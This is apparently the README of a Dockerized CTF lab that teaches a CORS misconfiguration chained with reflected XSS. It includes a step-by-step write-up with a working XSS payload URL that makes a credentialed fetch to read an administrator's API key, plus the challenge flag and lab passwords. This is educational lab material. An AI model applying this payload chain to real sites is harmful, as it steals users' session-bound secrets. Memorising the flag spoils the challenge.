
# CORSLab

> Professional Dockerized CTF laboratory designed to teach and practice real-world CORS misconfigurations through realistic web applications, progressive exploitation chains, and hands-on attack techniques

[![Docker](https://img.shields.io/badge/Docker-Ready-blue?logo=docker)](https://hub.docker.com/r/haqtor/cors-lab)
[![PHP](https://img.shields.io/badge/PHP-8.2-purple?logo=php)]()
[![Apache](https://img.shields.io/badge/Apache-2.4-red?logo=apache)]()
[![SQLite](https://img.shields.io/badge/SQLite-3-blue?logo=sqlite)]()
[![Version](https://img.shields.io/badge/Version-v1.0-red)]()
[![License](https://img.shields.io/badge/License-MIT-green)]()
[![Challenges](https://img.shields.io/badge/Challenges-1-green)]()
[![Points](https://img.shields.io/badge/Total%20Points-100-orange)]()

---

## Table of Contents

- [Overview](#overview)
- [Quick Start](#quick-start)
- [Hosts File Setup](#hosts-file-setup)
- [Why CORSLab](#why-corslab)
- [Challenges](#challenges)
- [Challenge Write-ups](#challenge-write-ups)
- [Learning Objectives](#learning-objectives)
- [Features](#features)
- [Architecture](#architecture)
- [Project Structure](#project-structure)
- [How to Defend](#how-to-defend)
- [Accounts](#accounts)
- [Docker Hub](#docker-hub)
- [Author](#author)

---

## Overview

| Item | Value |
|:-----|:------|
| Challenges | 1 |
| Difficulty | Hard |
| Platform | Docker |
| Backend | PHP 8.2 |
| Database | SQLite |
| Total Points | 100 |
| Target Audience | CTF Players, Students, Pentesters |
| Estimated Time | 30 to 60 Minutes |
| Based On | PortSwigger Web Security Academy |

---

## Quick Start

### Pull from Docker Hub

```bash
docker pull haqtor/cors-lab:v1.0
docker run -d -p 8093:80 haqtor/cors-lab:v1.0
```

> **Important:** You must complete the [Hosts File Setup](#hosts-file-setup) before visiting the lab. The vulnerability requires a real subdomain relationship.

### Build from Source

```bash
git clone https://github.com/belsopky/cors-lab.git
cd cors-lab
docker-compose up --build -d
```

Open `http://zdomain.test:8093`

---

## Hosts File Setup

This lab requires a real subdomain relationship between `zdomain.test` and `stock.zdomain.test`. Add the following line to your hosts file:

```
127.0.0.1  zdomain.test stock.zdomain.test
```

| OS | File Location |
|:---|:-------------|
| Linux / macOS | `/etc/hosts` (edit with `sudo nano /etc/hosts`) |
| Windows | `C:\Windows\System32\drivers\etc\hosts` (open as Administrator) |

> **Why is this needed?** The CORS vulnerability is only meaningful when `stock.zdomain.test` is a real subdomain of `zdomain.test`. Without this, the browser treats them as unrelated hosts and the attack chain cannot be demonstrated accurately.

---

## Why CORSLab

- Real-world CORS misconfiguration based on a PortSwigger PRACTITIONER lab
- Docker Ready, one command to start
- PHP + Apache + SQLite stack
- Full attack chain, not just a theory explanation
- XSS chained with CORS to achieve cross-origin data exfiltration
- Flag only appears after submitting the actual stolen API key
- Toggleable hints for guided learning
- No exploit server needed, payload and instructions included on the challenge page

---

## Challenges

| ID | Challenge | Category | Vulnerability | Points | Difficulty |
|:--:|:----------|:---------|:--------------|:------:|:----------:|
| 1 | CORS With Trusted Insecure Protocols | Web Security | CORS + XSS Chain | 100 | Hard |

**Total: 100 Points**

---

## Challenge Write-ups

### Challenge 1: CORS With Trusted Insecure Protocols

**Vulnerability:** Cross-Origin Resource Sharing misconfiguration combined with reflected XSS

**Scenario:** The main application exposes a sensitive `/accountdetails.php` endpoint that returns the logged-in user's API key as JSON. It sets `Access-Control-Allow-Credentials: true` and is intended to only trust HTTPS subdomains. However, the regex check accepts both `http://` and `https://` for any subdomain of `zdomain.test`, reflecting the origin verbatim into `Access-Control-Allow-Origin`.

On its own, this is not exploitable from an arbitrary outside origin. But the stock checker page at `stock.zdomain.test` has a reflected XSS bug in the `productId` parameter. Since `stock.zdomain.test` matches the CORS pattern, JavaScript executing in that subdomain context can make a credentialed cross-origin request to `/accountdetails.php` and read the response, including another user's API key.

**Step 1: Confirm the CORS bug**

Send a request to `/accountdetails.php` with a forged `Origin` header:

```http
GET /accountdetails.php HTTP/1.1
Host: zdomain.test:8093
Origin: http://stock.zdomain.test:8093
Cookie: PHPSESSID=<your_session>
```

Observe that the response reflects the origin back:

```http
Access-Control-Allow-Origin: http://stock.zdomain.test:8093
Access-Control-Allow-Credentials: true
```

**Step 2: Confirm the XSS bug**

Visit this URL in your browser:

```
http://stock.zdomain.test:8093/stock.php?productId=<script>alert(1)</script>&storeId=1
```

The alert fires, confirming the `productId` parameter is reflected without encoding.

**Step 3: Set up two browser contexts**

- **Main session:** logged in as `wiener` (the attacker's perspective)
- **Second context (incognito):** logged in as `administrator` (the victim whose key you're stealing)

**Step 4: Build and trigger the payload**

Use the following URL as the exploit. Trigger it inside the administrator's browser context (navigate to it in the incognito window):

```
http://stock.zdomain.test:8093/stock.php?productId=1<script>
fetch('http://zdomain.test:8093/accountdetails.php',{credentials:'include'})
  .then(r=>r.text())
  .then(t=>alert(t));
</script>&storeId=1
```

The fetch runs in `stock.zdomain.test`'s origin, satisfies the CORS check, includes the administrator's session cookie automatically, and the alert reveals the JSON response containing the API key.

**Step 5: Submit the stolen key**

Copy the `api_key` value from the alert, go back to your `wiener` session, and submit it on `challenge1.php`. The challenge is solved when the key matches.

**Flag:**
```diff
+ CATF{cors_01_trusted_insecure_protocols_saly_alal_ELNABY}
```

---

## Learning Objectives

After completing this lab you will understand:

- How CORS works and what `Access-Control-Allow-Credentials: true` means in practice
- Why protocol (HTTP vs HTTPS) matters in CORS origin validation
- How a reflected XSS on a trusted subdomain bypasses CORS protections entirely
- Why `Access-Control-Allow-Origin: *` cannot be combined with `Allow-Credentials: true`
- How SameSite cookie restrictions interact (or don't) with CORS
- How to confirm a CORS misconfiguration using proxy tools
- Chaining two separate bugs (CORS + XSS) into a single impact

---

## Features

- Flag appears only after submitting the actual stolen API key
- Real-time challenge status tracking
- Scoring system with progress bar
- Toggleable hints per challenge
- One-click lab reset
- Completion page
- Login system with role-based access
- Dashboard with challenge status

---

## Architecture

```
Browser (wiener session)
         |
         | triggers XSS via subdomain URL
         v
stock.zdomain.test:8093 (Apache)
         |
         | fetch() with credentials from subdomain origin
         v
zdomain.test:8093/accountdetails.php
         |
         | CORS check: origin matches regex (http:// accepted)
         | Access-Control-Allow-Origin: http://stock.zdomain.test:8093
         | Access-Control-Allow-Credentials: true
         v
Returns administrator's API key in JSON response
```

---

## Project Structure

```
cors-lab/
├── Dockerfile
├── docker-compose.yml
├── README.md
└── src/
    ├── config.php
    ├── style.css
    ├── index.php
    ├── login.php
    ├── logout.php
    ├── dashboard.php
    ├── scenarios.php
    ├── completion.php
    ├── reset.php
    ├── accountdetails.php
    ├── stock.php
    ├── challenge1.php
    ├── .markers/
    └── .uploads/
```

---

## How to Defend

- Maintain an explicit allowlist of trusted origins instead of using regex patterns
- Always require `https://` in CORS origin validation, never accept `http://` for sensitive endpoints
- Never combine `Access-Control-Allow-Credentials: true` with a wildcard or overly permissive `Access-Control-Allow-Origin`
- Treat subdomains as separate security boundaries; a compromised or vulnerable subdomain should not grant access to the main domain's sensitive APIs
- Encode all user-supplied input reflected into HTML responses (preventing the XSS that made this chain possible)
- Apply Content Security Policy headers to limit what scripts can do even if XSS occurs
- Audit all CORS configurations regularly, especially when adding new subdomains

---

## Accounts

| Username | Password | Role |
|:---------|:---------|:-----|
| wiener | peter | user |
| carlos | montoya | user |
| administrator | jT6y_wQ3nRp8 | admin |

> The administrator credentials are provided only so you can set up and test your own exploit chain (in a second browser context). A real attacker would not know these.

---

## Docker Hub

Pull the latest image:

```bash
docker pull haqtor/cors-lab:v1.0
```

[Docker Hub Repository](https://hub.docker.com/r/haqtor/cors-lab)

---

## Author

**Bassam Elsopky (HaQtor)**

- Junior Penetration Tester
- Bug Bounty Hunter
- [GitHub](https://github.com/belsopky)
- [LinkedIn](https://www.linkedin.com/in/bassam-elsopky-814ba1331/)
- [Docker Hub](https://hub.docker.com/r/haqtor/cors-lab)

---

If this project helped you consider giving it a star

---

## Disclaimer

This project is for educational purposes only. Do not use on any system you do not own or have explicit permission to test.
